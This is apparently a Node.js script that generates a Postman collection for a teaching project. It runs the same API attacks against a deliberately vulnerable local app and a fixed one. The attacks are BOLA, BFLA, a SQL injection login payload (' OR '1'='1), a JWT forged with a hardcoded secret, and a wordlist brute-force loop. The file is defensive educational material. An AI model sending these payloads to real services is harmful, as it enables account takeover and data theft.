// Generates postman/broken-vs-fixed-api.postman_collection.json
//   npm run postman:build
//
// The collection has two folders with the SAME attack requests:
//   - "Vulnerable app (3001)": each request's test asserts the exploit SUCCEEDED.
//   - "Fixed app (3002)":      each request's test asserts the attack was BLOCKED.
// Run each folder with the Collection Runner: all-green in both folders means
// "every flaw is exploitable on the vulnerable app and blocked on the fixed one".

const fs = require('fs');
const path = require('path');
const jwt = require('jsonwebtoken');

// Flaw #6: an attacker who read the source code knows the secret and can sign a token.
const FORGED_ADMIN_TOKEN = jwt.sign({ sub: '1' }, 'secret123', { expiresIn: '3650d' });

const lines = (s) => s.trim().split('\n');
const json = (obj) => JSON.stringify(obj, null, 2);

function item({ name, description, method, urlVar, urlPath, token, body, test, headers = [] }) {
  const hdrs = [...headers];
  if (body !== undefined) hdrs.push({ key: 'Content-Type', value: 'application/json' });
  if (token) hdrs.push({ key: 'Authorization', value: `Bearer ${token}` });
  const segments = urlPath.split('/').filter(Boolean);
  return {
    name,
    event: [{ listen: 'test', script: { type: 'text/javascript', exec: lines(test) } }],
    request: {
      method,
      header: hdrs,
      ...(body !== undefined && {
        body: { mode: 'raw', raw: body, options: { raw: { language: 'json' } } },
      }),
      url: { raw: `{{${urlVar}}}/${segments.join('/')}`, host: [`{{${urlVar}}}`], path: segments },
      description,
    },
  };
}

function folder(t) {
  const { k, urlVar, exploit } = t;
  const ALICE = `{{${k}_alice_token}}`;
  const BOB = `{{${k}_bob_token}}`;
  const verdict = exploit ? 'EXPLOIT SUCCEEDED' : 'BLOCKED';
  const items = [];

  // ---- Setup -------------------------------------------------------------
  const loginTest = (who) => `
pm.test('Setup: logged in as ${who}', () => {
  pm.response.to.have.status(200);
  pm.collectionVariables.set('${k}_${who}_token', pm.response.json().token);
});`;
  items.push(
    item({
      name: 'Setup - log in as alice',
      description: 'Normal login. Stores alice\'s token for the later requests.',
      method: 'POST', urlVar, urlPath: '/auth/login',
      body: json({ username: 'alice', password: 'alice-pass-123' }),
      test: loginTest('alice'),
    }),
    item({
      name: 'Setup - log in as bob',
      description: 'Normal login. Bob is the ATTACKER in the next requests (a normal logged-in user).',
      method: 'POST', urlVar, urlPath: '/auth/login',
      body: json({ username: 'bob', password: 'bob-pass-123' }),
      test: loginTest('bob'),
    })
  );

  // ---- Flaw 1: BOLA ------------------------------------------------------
  items.push(
    item({
      name: 'FLAW 1 - BOLA: bob reads alice\'s booking (id 1)',
      description:
        'API1 Broken Object Level Authorization. Bob is logged in as himself, but asks for booking 1, which belongs to alice.\n\n' +
        'Vulnerable: 200 and alice\'s private notes. Fixed: 404.',
      method: 'GET', urlVar, urlPath: '/bookings/1', token: BOB,
      test: exploit
        ? `
pm.test('${verdict}: bob read alice\\'s private booking', () => {
  pm.response.to.have.status(200);
  pm.expect(pm.response.json().notes).to.include('Private');
});`
        : `
pm.test('${verdict}: bob cannot read alice\\'s booking (403/404)', () => {
  pm.expect([403, 404]).to.include(pm.response.code);
  pm.expect(pm.response.json()).to.not.have.property('notes');
});`,
    })
  );

  // ---- Flaw 2: BFLA ------------------------------------------------------
  items.push(
    item({
      name: 'Setup - register a throwaway victim user',
      description: 'Creates a disposable user so the delete attack does not destroy alice or bob, and the collection can be re-run.',
      method: 'POST', urlVar, urlPath: '/auth/register',
      body: json({ username: 'victim-{{$timestamp}}', password: 'victim-pass-123' }),
      test: `
pm.test('Setup: victim user created', () => {
  pm.response.to.have.status(201);
  pm.collectionVariables.set('${k}_victim_id', pm.response.json().id);
});`,
    }),
    item({
      name: 'FLAW 2 - BFLA: bob (normal user) calls the admin delete endpoint',
      description:
        'API5 Broken Function Level Authorization. DELETE /admin/users/:id is meant for admins only.\n\n' +
        'Vulnerable: 204, the user is deleted by a non-admin. Fixed: 403.',
      method: 'DELETE', urlVar, urlPath: `/admin/users/{{${k}_victim_id}}`, token: BOB,
      test: exploit
        ? `
pm.test('${verdict}: a normal user deleted another user via the admin endpoint', () => {
  pm.response.to.have.status(204);
});`
        : `
pm.test('${verdict}: a normal user gets 403 on the admin endpoint', () => {
  pm.response.to.have.status(403);
});`,
    })
  );

  // ---- Flaw 4: SQL injection (before brute force, which exhausts the fixed app's limiter)
  items.push(
    item({
      name: 'FLAW 4 - SQL injection: log in as alice WITHOUT her password',
      description:
        'The password field is ' + "`' OR '1'='1`" + '. In the vulnerable app the query becomes:\n\n' +
        "`SELECT * FROM users WHERE username = 'alice' AND password = '' OR '1'='1'`\n\n" +
        'The OR makes the condition true for every row, and the database returns the FIRST row: the admin.\n\n' +
        'Vulnerable: 200 and a token for user id 1 (admin). Fixed: 401.',
      method: 'POST', urlVar, urlPath: '/auth/login',
      body: json({ username: 'alice', password: "' OR '1'='1" }),
      test: exploit
        ? `
pm.test('${verdict}: logged in with no valid password, and became the admin (user id 1)', () => {
  pm.response.to.have.status(200);
  const token = pm.response.json().token;
  pm.expect(token).to.be.a('string');
  const payload = JSON.parse(atob(token.split('.')[1].replace(/-/g, '+').replace(/_/g, '/')));
  pm.expect(payload.sub).to.eql('1');
});`
        : `
pm.test('${verdict}: injection payload rejected with 401, no token issued', () => {
  pm.response.to.have.status(401);
  pm.expect(pm.response.json()).to.not.have.property('token');
});`,
    })
  );

  // ---- Flaw 5: excessive data exposure ----------------------------------
  items.push(
    item({
      name: 'FLAW 5 - Excessive data exposure: GET /users/me',
      description:
        'API3 Excessive Data Exposure / Broken Object Property Level Authorization. The endpoint should return only what the client needs.\n\n' +
        'Vulnerable: the whole database row, including the PLAIN-TEXT password (flaw 3a), the role and an internal note. Fixed: only id and username.',
      method: 'GET', urlVar, urlPath: '/users/me', token: ALICE,
      test: exploit
        ? `
pm.test('${verdict}: response leaks the plain-text password and internal fields', () => {
  const body = pm.response.json();
  pm.expect(body.password).to.eql('alice-pass-123');
  pm.expect(body).to.have.property('role');
  pm.expect(body).to.have.property('internal_note');
});`
        : `
pm.test('${verdict}: response contains only id and username', () => {
  pm.expect(Object.keys(pm.response.json()).sort()).to.eql(['id', 'username']);
});`,
    })
  );

  // ---- Flaw 6 (bonus): forged JWT ---------------------------------------
  items.push(
    item({
      name: 'FLAW 6 (bonus) - Forged admin token signed with the hardcoded secret',
      description:
        'The vulnerable app signs tokens with the secret "secret123" written in its source code. Anyone who knows it can mint a token for any user. ' +
        'This token was created with {"sub":"1"} and that secret (you can reproduce it on jwt.io).\n\n' +
        'Vulnerable: 200, you are "admin" without ever logging in. Fixed: 401.',
      method: 'GET', urlVar, urlPath: '/users/me', token: '{{forged_admin_token}}',
      test: exploit
        ? `
pm.test('${verdict}: a forged token was accepted and identifies the admin', () => {
  pm.response.to.have.status(200);
  pm.expect(pm.response.json().username).to.eql('admin');
});`
        : `
pm.test('${verdict}: the forged token is rejected (401)', () => {
  pm.response.to.have.status(401);
});`,
    })
  );

  // ---- Flaw 3: brute force (last: it uses up the fixed app's login budget) -
  const bruteForceScript = `
// Sends this request (guess #1) and then 5 more guesses from a small wordlist.
const url = pm.collectionVariables.get('${urlVar}') + '/auth/login';
const candidates = ['123456', 'password', 'qwerty', 'letmein', 'welcome1', 'alice-pass-123'];
const statuses = [pm.response.code];
const accepted = pm.response.code === 200 ? [candidates[0]] : [];

function attempt(i) {
  if (i >= candidates.length) return finish();
  pm.sendRequest({
    url,
    method: 'POST',
    header: { 'Content-Type': 'application/json' },
    body: { mode: 'raw', raw: JSON.stringify({ username: 'alice', password: candidates[i] }) },
  }, (err, res) => {
    statuses.push(err ? 'error' : res.code);
    if (!err && res.code === 200) accepted.push(candidates[i]);
    attempt(i + 1);
  });
}

function finish() {
  console.log('Login attempt statuses (in order):', statuses.join(', '));
  ${
    exploit
      ? `pm.test('${verdict}: 6 rapid guesses, never throttled, and the password was found', () => {
    pm.expect(statuses).to.not.include(429);
    pm.expect(accepted).to.include('alice-pass-123');
  });`
      : `pm.test('${verdict}: guessing is throttled with 429 and the password is never found', () => {
    pm.expect(statuses).to.include(429);
    pm.expect(accepted).to.eql([]);
  });`
  }
}
attempt(1);`;

  items.push(
    item({
      name: 'FLAW 3 - Broken authentication: brute-force alice\'s password',
      description:
        'API2 Broken Authentication. There is no limit on login attempts, so an attacker can try a wordlist. ' +
        'This request is guess #1; the test script sends 5 more guesses (the right one is last). Open the Postman Console to see every status.\n\n' +
        'Vulnerable: no throttling and the password is found. Fixed: from the 5th attempt onward the server answers 429.\n\n' +
        'NOTE for the fixed app: the limit is 5 login attempts per minute per IP. Restart the fixed server (or wait a minute) before re-running this folder.',
      method: 'POST', urlVar, urlPath: '/auth/login',
      body: json({ username: 'alice', password: '123456' }),
      test: bruteForceScript,
    })
  );

  return {
    name: exploit ? 'A - Vulnerable app (http://127.0.0.1:3001): every attack should SUCCEED' : 'B - Fixed app (http://127.0.0.1:3002): the same attacks should be BLOCKED',
    item: items,
  };
}

const collection = {
  info: {
    name: 'Broken vs Fixed API',
    description:
      'Attack requests for the broken-vs-fixed-api learning project. Local use only.\n\n' +
      '1. Start the vulnerable app (npm run start:vulnerable) and run folder A with the Collection Runner.\n' +
      '2. Start the fixed app (npm run start:fixed) and run folder B.\n' +
      'All tests green in both folders = every flaw is exploitable on A and blocked on B.',
    schema: 'https://schema.getpostman.com/json/collection/v2.1.0/collection.json',
  },
  variable: [
    { key: 'vulnerable_url', value: 'http://127.0.0.1:3001' },
    { key: 'fixed_url', value: 'http://127.0.0.1:3002' },
    { key: 'forged_admin_token', value: FORGED_ADMIN_TOKEN },
  ],
  item: [
    folder({ k: 'v', urlVar: 'vulnerable_url', exploit: true }),
    folder({ k: 'f', urlVar: 'fixed_url', exploit: false }),
  ],
};

const out = path.join(__dirname, '..', 'postman', 'broken-vs-fixed-api.postman_collection.json');
fs.writeFileSync(out, JSON.stringify(collection, null, 2) + '\n');
console.log('Wrote', path.relative(process.cwd(), out));
